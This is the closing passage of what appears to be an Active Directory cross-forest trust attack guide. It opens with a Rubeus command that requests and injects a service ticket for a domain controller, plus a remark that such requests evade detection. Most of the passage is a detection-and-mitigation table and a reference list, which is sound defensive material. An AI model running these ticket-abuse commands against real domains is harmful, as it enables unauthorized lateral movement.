Rubeus.exe asktgs /service:cifs/techcorp-dc.techcorp.local /dc:techcorp-dc.techcorp.local /nowrap /ptt /ticket:<referral TGT>
```

🕵️ **OPSEC:** 🟢 / 🟡 These are all **real** Kerberos requests (nothing is forged), so they are hard to detect.

---

# 🛡️ Detection and protection

| Attack | Detection | Protection |
|---|---|---|
| **SID History (child → root)** | MDI "Suspicious SID History", 4769 with unusual ExtraSids | Treat **every DC in the forest as Tier 0**; the forest is the boundary |
| **Trust key abuse** | TDO extraction / `lsadump::trust`, unusual referral TGTs | Rotate trust keys, monitor DCSync on trust `$` accounts |
| **External / Forest trusts** | SIDs from another forest in PACs | Leave **SID Filtering** on (do not enable `/enablesidhistory`), **Selective Authentication** |
| **Cross-forest RBCD** | 4741 (a new machine by a trust account), 5136 | `MachineAccountQuota = 0`, review ACLs containing external SIDs |
| **FSPs / ACLs** | — (enumeration) | Clean up FSPs and external ACLs regularly |
| **PAM trust** | Logons from Shadow Principals | Truly protect the bastion as Tier-0, monitor Shadow Principal membership |
| **Trust account** | Logons with the `TRUSTING$` account | Selective Authentication on the trust |

| **Unconstrained + coercion across the forest** (harmj0y) | A TGT for a DC account from another forest on an Unconstrained server | `netdom trust ... /EnableTGTDelegation:No` (off by default since the July 2019 updates – KB4490425; turned on by the `0x800` flag), **Selective Authentication**, disable Spooler on DCs |
| **Cross-forest AD CS** | 4886/4887 with a UPN different from the requester | Review the templates on any CA trusted by other forests, strong mapping (KB5014754) |
| **Forest trust transitivity bypass** | Event 4675 | The February 2020 patch (CVE-2020-0665) |

---

# 📚 References

- [HackTricks – SID-History Injection](https://book.hacktricks.wiki/en/windows-hardening/active-directory-methodology/sid-history-injection.html)
- [HackTricks – External Forest Domain (One-Way)](https://book.hacktricks.wiki/en/windows-hardening/active-directory-methodology/external-forest-domain-oneway-inbound.html)
- [The Hacker Recipes – Trusts](https://www.thehacker.recipes/ad/movement/trusts/)
- [Microsoft – MS-PAC SID Filtering and Claims Transformation](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-pac/55fc19f2-55ba-4251-8a6a-103dd7c66280)
- [Microsoft – Privileged Access Management for AD DS (PAM / Shadow Principals)](https://learn.microsoft.com/en-us/microsoft-identity-manager/pam/privileged-identity-management-for-active-directory-domain-services)

- [dirkjanm – Forest trusts part 1: how does SID filtering work](https://dirkjanm.io/active-directory-forest-trusts-part-one-how-does-sid-filtering-work/)
- [dirkjanm – Forest trusts part 2: trust transitivity and a trust bypass (CVE-2020-0665)](https://dirkjanm.io/active-directory-forest-trusts-part-two-trust-transitivity/)
- [harmj0y – A Guide to Attacking Domain Trusts](https://blog.harmj0y.net/redteaming/a-guide-to-attacking-domain-trusts/)
- [harmj0y – Not A Security Boundary: Breaking Forest Trusts](https://blog.harmj0y.net/redteaming/not-a-security-boundary-breaking-forest-trusts/)
- [labofapenetrationtester – How NOT to use the PAM trust](https://www.labofapenetrationtester.com/2019/04/abusing-PAM.html)
- [Microsoft – MS-ADTS trustAttributes](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/e9a2d23c-c31e-4a6f-88a0-6646fdb51a3c)
- [Microsoft – Foreign Security Principals (MS-ADTS)](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/5aa09c90-c5db-4e97-98d0-b7cdd6bc1bfe)
- [DeepHacking – Active Directory Groups](https://blog.deephacking.tech/en/posts/active-directory-groups/)
- [TheITBros – Active Directory Groups](https://theitbros.com/active-directory-groups/)

